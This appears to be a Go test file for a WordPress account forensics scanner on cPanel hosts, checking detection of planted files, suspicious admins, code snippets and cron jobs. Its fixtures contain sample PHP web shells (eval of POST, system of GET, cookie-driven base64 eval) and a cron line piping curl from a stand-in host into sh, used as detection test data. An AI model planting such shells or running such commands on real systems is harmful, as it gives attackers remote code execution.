package acctforensics

import (
	"context"
	"database/sql"
	"errors"
	"os"
	"os/user"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	_ "modernc.org/sqlite"
)

// fixture builds a home for account "acme" under a temp dir. The scan's
// clock is a year ahead, so every fixture file is outside the window unless
// a test moves its mtime into it (ctime cannot be set from a test).
type fixture struct {
	t    *testing.T
	root string
	home string
	now  time.Time
}

func newFixture(t *testing.T) *fixture {
	t.Helper()
	root := t.TempDir()
	home := filepath.Join(root, "home", "acme")
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}
	return &fixture{t: t, root: root, home: home, now: time.Now().Add(365 * 24 * time.Hour)}
}

func (f *fixture) write(rel, content string) string {
	f.t.Helper()
	p := filepath.Join(f.home, rel)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		f.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		f.t.Fatal(err)
	}
	return p
}

// recent moves a file's mtime into the scan window.
func (f *fixture) recent(rel string) {
	f.t.Helper()
	ts := f.now.Add(-24 * time.Hour)
	if err := os.Chtimes(filepath.Join(f.home, rel), ts, ts); err != nil {
		f.t.Fatal(err)
	}
}

func (f *fixture) wpInstall(dir, version, dbName string) {
	f.write(filepath.Join(dir, "wp-includes", "version.php"), "<?php\n$wp_version = '"+version+"';\n")
	f.write(filepath.Join(dir, "wp-config.php"), "<?php\ndefine( 'DB_NAME', '"+dbName+"' );\ndefine('DB_HOST', 'localhost');\n$table_prefix = 'wp_';\n")
	f.write(filepath.Join(dir, "index.php"), "<?php require 'wp-blog-header.php';")
	f.write(filepath.Join(dir, "wp-admin", "admin.php"), "<?php // core")
	f.write(filepath.Join(dir, "wp-content", "plugins", "akismet", "akismet.php"), "<?php // plugin")
}

func (f *fixture) scanner(uid int) *Scanner {
	zero := 0
	return &Scanner{
		LookupUser: func(name string) (*user.User, error) {
			if name != "acme" {
				return nil, errors.New("unknown")
			}
			return &user.User{Username: "acme", Uid: strconv.Itoa(uid), HomeDir: f.home}, nil
		},
		CronDirs:    []string{filepath.Join(f.root, "cron")},
		CPanelDBDir: filepath.Join(f.root, "cpanel-databases"),
		MinUID:      &zero,
		Now:         func() time.Time { return f.now },
	}
}

func hasFinding(r *Report, kind, contains string) bool {
	for _, fd := range r.Findings {
		if fd.Kind == kind && strings.Contains(fd.Detail, contains) {
			return true
		}
	}
	return false
}

func TestScan_FilesSide(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "acme_wp")
	f.wpInstall("public_html/staging", "6.4.1", "acme_stg")
	f.write("public_html/wp-content/mu-plugins/ea_loader.php", "<?php eval($_POST['x']);")
	f.recent("public_html/wp-content/mu-plugins/ea_loader.php")
	f.write("public_html/wp-content/uploads/2026/11/x.php", "<?php system($_GET['c']);")
	f.write("public_html/wp-content/uploads/index.php", "<?php // Silence is golden.")
	f.write("public_html/wp-content/cache/background-css/a.php", "<?php")
	f.write("public_html/wp-content/plugins/wp-file-manager/file_folder_manager.php", "<?php")
	f.write("public_html/wp-content/plugins/wp-helper-lite/x.php", "<?php")
	f.write("public_html/wp-content/themes/twenty/blank.php", "")
	f.write("public_html/wp-content/plugins/akismet/new.php", "<?php // updated")
	f.recent("public_html/wp-content/plugins/akismet/new.php")
	f.recent("public_html/wp-admin/admin.php")
	f.write("public_html/.htaccess", "RewriteEngine On")
	f.recent("public_html/.htaccess")
	f.write("public_html/oldsite/ind/sh.php", "<?php include($_GET['file']);")
	f.write("mail/new/sh.php", "skipped: mail is never walked")
	f.write("public_html/sh.php", "<?php")
	if err := os.Symlink("/etc", filepath.Join(f.home, "public_html", "etc-link")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../oldsite", filepath.Join(f.home, "public_html", "staging", "inside")); err != nil {
		t.Fatal(err)
	}
	f.write("../../cron/acme", "# m h dom mon dow command\n*/5 * * * * curl -s http://x.example/a | sh\n0 3 * * * /usr/local/bin/php /home/acme/public_html/wp-cron.php\n")

	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if r.Truncated {
		t.Fatalf("truncated: %s", r.TruncatedReason)
	}
	if len(r.Installs) != 2 {
		t.Fatalf("installs = %d, want 2: %+v", len(r.Installs), r.Installs)
	}
	main := r.Installs[0]
	if main.Path != filepath.Join(f.home, "public_html") || main.WPVersion != "6.5.2" {
		t.Fatalf("first install = %s %s", main.Path, main.WPVersion)
	}
	if c := main.Config; c.Error != "" || c.DBName != "acme_wp" || c.TablePrefix != "wp_" || c.DBHost != "localhost" {
		t.Fatalf("config = %+v", c)
	}
	if main.PHPInUploadsCount != 1 {
		t.Errorf("php_in_uploads = %d, want 1 (the silence index.php is not one)", main.PHPInUploadsCount)
	}
	if main.ZeroBytePHPCount != 1 {
		t.Errorf("zero_byte_php = %d, want 1", main.ZeroBytePHPCount)
	}
	if main.RecentPHPCount != 2 || main.RecentPHPByComponent["plugins/akismet"] != 1 || main.RecentPHPByComponent["mu-plugins"] != 1 {
		t.Errorf("recent = %d %v", main.RecentPHPCount, main.RecentPHPByComponent)
	}
	if main.CoreChangedCount != 1 {
		t.Errorf("core_changed = %d, want 1", main.CoreChangedCount)
	}

	for _, want := range []struct{ kind, sub string }{
		{"ioc_name", "mu-plugins/ea_loader.php"},
		{"ioc_name", "plugins/wp-file-manager"},
		{"ioc_name", "plugins/wp-helper-lite"},
		{"ioc_name", "public_html/sh.php"},
		{"ioc_name", "oldsite/ind/sh.php"},
		{"php_in_uploads", "uploads/2026/11/x.php"},
		{"php_in_cache", "background-css/a.php"},
		{"mu_plugin_changed", "ea_loader.php"},
		{"zero_byte_php", "blank.php"},
		{"core_changed", "wp-admin/admin.php"},
		{"symlink_out_of_home", "/etc"},
		{"htaccess_changed", "public_html/.htaccess"},
		{"cron_suspicious", "curl -s"},
	} {
		if !hasFinding(r, want.kind, want.sub) {
			t.Errorf("missing finding %s ~ %q", want.kind, want.sub)
		}
	}
	if hasFinding(r, "ioc_name", "mail/new") {
		t.Error("mail/ must not be walked")
	}
	if hasFinding(r, "symlink_out_of_home", "inside") {
		t.Error("a symlink inside the home is not a finding")
	}
	// public_html/sh.php sits at an install root: reported once, on the install.
	n := 0
	for _, fd := range r.Findings {
		if fd.Kind == "ioc_name" && strings.Contains(fd.Detail, filepath.Join(f.home, "public_html", "sh.php")+":") {
			n++
		}
	}
	if n != 1 {
		t.Errorf("public_html/sh.php reported %d times, want 1", n)
	}
	if r.Crontab == nil || !r.Crontab.Found || len(r.Crontab.Lines) != 2 || len(r.Crontab.Suspicious) != 1 {
		t.Errorf("crontab = %+v", r.Crontab)
	}
	// No OpenDB: each install says why its database was not read.
	if main.DB == nil || main.DB.Skipped == "" {
		t.Errorf("db = %+v, want skipped", main.DB)
	}
	// Severity order.
	last := -1
	for _, fd := range r.Findings {
		if sevRank[fd.Severity] < last {
			t.Fatalf("findings not sorted worst first: %+v", r.Findings)
		}
		last = sevRank[fd.Severity]
	}
}

func TestScan_ConfigNotOwnedIsNotUsed(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "acme_wp")
	// The account's uid differs from the fixture files' owner.
	r, err := f.scanner(os.Getuid()+1).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	c := r.Installs[0].Config
	if c.DBName != "" || !strings.Contains(c.Error, "not owned") {
		t.Fatalf("config = %+v, want refused", c)
	}
	if r.Installs[0].DB.Skipped == "" {
		t.Fatal("database must not be read through a config the account does not own")
	}
}

func TestScan_ConfigInParentDir(t *testing.T) {
	f := newFixture(t)
	f.write("public_html/wp-includes/version.php", "<?php $wp_version = '6.6';")
	f.write("wp-config.php", "<?php define('DB_NAME','acme_wp'); $table_prefix='x1_';")
	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Config; c.DBName != "acme_wp" || c.TablePrefix != "x1_" {
		t.Fatalf("config = %+v", c)
	}
}

func TestScan_RefusesBadAccounts(t *testing.T) {
	f := newFixture(t)
	s := f.scanner(os.Getuid())
	for _, tc := range []struct {
		user string
		want error
	}{
		{"../etc", ErrInvalidUser},
		{"Acme", ErrInvalidUser},
		{"", ErrInvalidUser},
		{"nobodyhere", ErrUnknownUser},
	} {
		if _, err := s.Scan(context.Background(), Options{User: tc.user}); !errors.Is(err, tc.want) {
			t.Errorf("%q: err = %v, want %v", tc.user, err, tc.want)
		}
	}
	min := 1000
	s.MinUID = &min
	if _, err := f.scanner(10).Scan(context.Background(), Options{User: "acme"}); err != nil {
		t.Fatalf("MinUID 0 scanner refused: %v", err)
	}
	s2 := f.scanner(10)
	s2.MinUID = &min
	if _, err := s2.Scan(context.Background(), Options{User: "acme"}); !errors.Is(err, ErrNotAccount) {
		t.Fatalf("system uid: err = %v, want ErrNotAccount", err)
	}
	s3 := f.scanner(os.Getuid())
	s3.LookupUser = func(string) (*user.User, error) {
		return &user.User{Uid: strconv.Itoa(os.Getuid()), HomeDir: "/"}, nil
	}
	if _, err := s3.Scan(context.Background(), Options{User: "acme"}); !errors.Is(err, ErrNotAccount) {
		t.Fatalf("home /: err = %v, want ErrNotAccount", err)
	}
}

func TestScan_EntryLimitTruncates(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "acme_wp")
	for i := 0; i < 50; i++ {
		f.write(filepath.Join("public_html", "wp-content", "plugins", "p", strconv.Itoa(i)+".php"), "<?php")
	}
	s := f.scanner(os.Getuid())
	s.MaxEntries = 20
	r, err := s.Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if !r.Truncated || r.TruncatedReason != "entry limit reached" {
		t.Fatalf("truncated = %v %q", r.Truncated, r.TruncatedReason)
	}
	if len(r.Findings) == 0 || r.Findings[0].Kind != "scan_truncated" {
		t.Fatalf("a truncated scan must lead with scan_truncated: %+v", r.Findings)
	}
}

func TestScan_DaysClamped(t *testing.T) {
	f := newFixture(t)
	s := f.scanner(os.Getuid())
	r, _ := s.Scan(context.Background(), Options{User: "acme", Days: 9999})
	if r.WindowDays != MaxDays {
		t.Fatalf("days = %d", r.WindowDays)
	}
	r, _ = s.Scan(context.Background(), Options{User: "acme"})
	if r.WindowDays != DefaultDays {
		t.Fatalf("days = %d", r.WindowDays)
	}
}

// openWPDB builds a SQLite stand-in for MySQL: the WordPress database is an
// attached file named like the cPanel database, so `acme_wp`.`wp_users`
// resolves as it does on MySQL.
func openWPDB(t *testing.T, dbName string, stmts []string) func(context.Context) (*sql.DB, error) {
	t.Helper()
	dir := t.TempDir()
	wp := filepath.Join(dir, dbName+".db")
	seed, err := sql.Open("sqlite", wp)
	if err != nil {
		t.Fatal(err)
	}
	for _, s := range stmts {
		if _, err := seed.Exec(s); err != nil {
			t.Fatalf("%s: %v", s, err)
		}
	}
	seed.Close()
	return func(ctx context.Context) (*sql.DB, error) {
		db, err := sql.Open("sqlite", filepath.Join(dir, "main.db"))
		if err != nil {
			return nil, err
		}
		db.SetMaxOpenConns(1)
		db.SetMaxIdleConns(1)
		if _, err := db.ExecContext(ctx, "ATTACH DATABASE '"+wp+"' AS "+dbName); err != nil {
			db.Close()
			return nil, err
		}
		return db, nil
	}
}

var wpSchema = []string{
	"CREATE TABLE wp_users (ID INTEGER PRIMARY KEY, user_login TEXT, user_email TEXT, user_registered TEXT)",
	"CREATE TABLE wp_usermeta (umeta_id INTEGER PRIMARY KEY, user_id INTEGER, meta_key TEXT, meta_value TEXT)",
	"CREATE TABLE wp_options (option_id INTEGER PRIMARY KEY, option_name TEXT, option_value TEXT)",
	"CREATE TABLE wp_posts (ID INTEGER PRIMARY KEY, post_title TEXT, post_status TEXT, post_modified TEXT, post_content TEXT, post_type TEXT)",
}

func TestScan_DatabaseSide(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "acme_wp")
	inWindow := f.now.Add(-48 * time.Hour).UTC().Format("2006-01-02 15:04:05")
	stmts := append([]string{}, wpSchema...)
	stmts = append(stmts,
		`INSERT INTO wp_users VALUES (1,'owner','owner@example.gr','2020-01-01 10:00:00'),(2,'Owner','','`+inWindow+`'),(3,'editor','ed@example.gr','2021-01-01 00:00:00')`,
		`INSERT INTO wp_usermeta (user_id, meta_key, meta_value) VALUES
			(1,'wp_capabilities','a:1:{s:13:"administrator";b:1;}'),
			(2,'wp_capabilities','a:1:{s:13:"administrator";s:1:"1";}'),
			(3,'wp_capabilities','a:1:{s:6:"editor";b:1;}'),
			(1,'_application_passwords','a:1:{i:0;a:1:{s:4:"name";s:3:"app";}}'),
			(3,'_application_passwords','a:0:{}')`,
		`INSERT INTO wp_options (option_name, option_value) VALUES
			('siteurl','https://acme.example'),
			('active_plugins','a:2:{i:0;s:39:"wp-file-manager/file_folder_manager.php";i:1;s:19:"akismet/akismet.php";}')`,
		`INSERT INTO wp_posts VALUES
			(10,'Backdoor','publish','2023-12-01 00:00:00','<?php eval(base64_decode($_COOKIE["k"]));','wpcode'),
			(11,'GA tag','publish','2024-01-01 00:00:00','<script>gtag()</script>','wpcode'),
			(12,'Hello','publish','2024-01-01 00:00:00','eval( in a blog post is not a snippet','post')`,
	)
	s := f.scanner(os.Getuid())
	s.OpenDB = openWPDB(t, "acme_wp", stmts)
	r, err := s.Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	d := r.Installs[0].DB
	if d == nil || d.Skipped != "" || len(d.Errors) != 0 {
		t.Fatalf("db = %+v", d)
	}
	if d.SiteURL != "https://acme.example" || len(d.ActivePlugins) != 2 {
		t.Errorf("options: %q %v", d.SiteURL, d.ActivePlugins)
	}
	if d.AdminCount != 2 {
		t.Fatalf("admins = %+v", d.Admins)
	}
	flags := map[string]string{}
	for _, a := range d.Admins {
		flags[a.Login] = strings.Join(a.Flags, ",")
	}
	if flags["owner"] != "duplicate_login,has_application_password" {
		t.Errorf("owner flags = %q", flags["owner"])
	}
	if flags["Owner"] != "no_email,duplicate_login,caps_not_written_by_wordpress,registered_in_window" {
		t.Errorf("Owner flags = %q", flags["Owner"])
	}
	if d.WPCode == nil || d.WPCode.Total != 2 || len(d.WPCode.Suspicious) != 1 || d.WPCode.Suspicious[0].Strength != "strong" {
		t.Fatalf("wpcode = %+v", d.WPCode)
	}
	if got := strings.Join(d.WPCode.Suspicious[0].Matches, ","); got != "eval,base64_decode,$_cookie" {
		t.Errorf("matches = %q", got)
	}
	if d.CodeSnippets != nil {
		t.Errorf("code snippets table absent: want nil, got %+v", d.CodeSnippets)
	}
	for _, want := range []struct{ kind, sub string }{
		{"admin_caps_not_written_by_wordpress", `"Owner"`},
		{"admin_registered_in_window", `"Owner"`},
		{"admin_duplicate_login", `"owner"`},
		{"admin_has_application_password", `"owner"`},
		{"ioc_plugin_active", "wp-file-manager"},
		{"snippet_suspicious", "Backdoor"},
	} {
		if !hasFinding(r, want.kind, want.sub) {
			t.Errorf("missing finding %s ~ %q", want.kind, want.sub)
		}
	}
}

func TestScan_DatabaseNotOwnedIsNotRead(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "other_wp")
	s := f.scanner(os.Getuid())
	s.OpenDB = func(context.Context) (*sql.DB, error) {
		t.Fatal("a database without the account's prefix must never be opened")
		return nil, nil
	}
	r, err := s.Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(r.Installs[0].DB.Skipped, "prefix") {
		t.Fatalf("db = %+v", r.Installs[0].DB)
	}
}

func TestDBOwnedAndLocalHost(t *testing.T) {
	cp := map[string]bool{"longuser_wp": true, "noprefixdb": true}
	for _, tc := range []struct {
		user, db string
		haveMap  bool
		want     bool
	}{
		{"acme", "acme_wp", false, true},
		{"acme", "acmex_wp", false, false},
		// Without cPanel's map the 8-character prefix is not proof: it can
		// be another account's full prefix.
		{"longusername", "longuser_wp", false, false},
		{"longusername", "longusername_wp", false, true},
		{"longusername", "longuse_wp", false, false},
		// With the map, the map decides.
		{"longusername", "longuser_wp", true, true},
		{"longusername", "noprefixdb", true, true},
		{"longusername", "longusername_other", true, false},
	} {
		if got := dbOwned(tc.user, tc.db, cp, tc.haveMap); got != tc.want {
			t.Errorf("dbOwned(%q,%q,map=%v) = %v", tc.user, tc.db, tc.haveMap, got)
		}
	}
	for h, want := range map[string]bool{"": true, "localhost": true, "localhost:/var/lib/mysql/mysql.sock": true, "127.0.0.1:3306": true, "db.example.com": false} {
		if localHost(h) != want {
			t.Errorf("localHost(%q) != %v", h, want)
		}
	}
}

func TestSnippetStoreFailureIsNotClean(t *testing.T) {
	db, err := sql.Open("sqlite", filepath.Join(t.TempDir(), "x.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer db.Close()
	if r := readSnippets(context.Background(), db, "SELECT 1 FROM no_such_table"); r != nil {
		t.Fatalf("absent table: want nil, got %+v", r)
	}
	if r := readSnippets(context.Background(), db, "SELECT broken syntax here ("); r == nil || r.Error == "" {
		t.Fatalf("a failed read must say so: %+v", r)
	}
}

func TestScan_TruncatedKeepsNewest50(t *testing.T) {
	f := newFixture(t)
	f.wpInstall("public_html", "6.5.2", "acme_wp")
	for i := 0; i < 80; i++ {
		rel := filepath.Join("public_html", "wp-content", "plugins", "a", strconv.Itoa(i)+".php")
		f.write(rel, "<?php")
		f.recent(rel)
	}
	for i := 0; i < 20; i++ {
		f.write(filepath.Join("public_html", "wp-content", "uploads", strconv.Itoa(i)+".jpg"), "x")
	}
	full, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil || full.Truncated {
		t.Fatalf("full scan: %v %v", err, full.TruncatedReason)
	}
	s := f.scanner(os.Getuid())
	s.MaxEntries = full.EntriesVisited - 5 // stops in uploads, after the plugins
	r, err := s.Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	in := r.Installs[0]
	if !r.Truncated || in.RecentPHPCount != 80 || len(in.RecentPHP) != 50 {
		t.Fatalf("truncated=%v count=%d len=%d, want true 80 50", r.Truncated, in.RecentPHPCount, len(in.RecentPHP))
	}
}

func TestScan_CrontabUnreadableIsNotAbsent(t *testing.T) {
	f := newFixture(t)
	if err := os.MkdirAll(filepath.Join(f.root, "cron", "acme"), 0o755); err != nil {
		t.Fatal(err)
	}
	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if r.Crontab.Found || r.Crontab.Error == "" || !hasFinding(r, "crontab_unreadable", "did not run") {
		t.Fatalf("crontab = %+v", r.Crontab)
	}
	f2 := newFixture(t)
	r, _ = f2.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if r.Crontab.Found || r.Crontab.Error != "" || hasFinding(r, "crontab_unreadable", "") {
		t.Fatalf("absent crontab: %+v", r.Crontab)
	}
}

func TestReadConfig_SkipsCommentedDefines(t *testing.T) {
	f := newFixture(t)
	f.write("public_html/wp-includes/version.php", "<?php $wp_version = '6.6';")
	f.write("public_html/wp-config.php", `<?php
// define('DB_NAME', 'acme_old');
# define('DB_NAME', 'acme_hash');
/* define('DB_NAME', 'acme_block');
   $table_prefix = 'old_'; */
define('DB_NAME', 'acme_wp'); // live
define('DB_NAME', 'acme_second'); // PHP ignores a redefinition
$table_prefix = 'wp_';
`)
	r, err := f.scanner(os.Getuid()).Scan(context.Background(), Options{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Config; c.DBName != "acme_wp" || c.TablePrefix != "wp_" {
		t.Fatalf("config = %+v", c)
	}
}
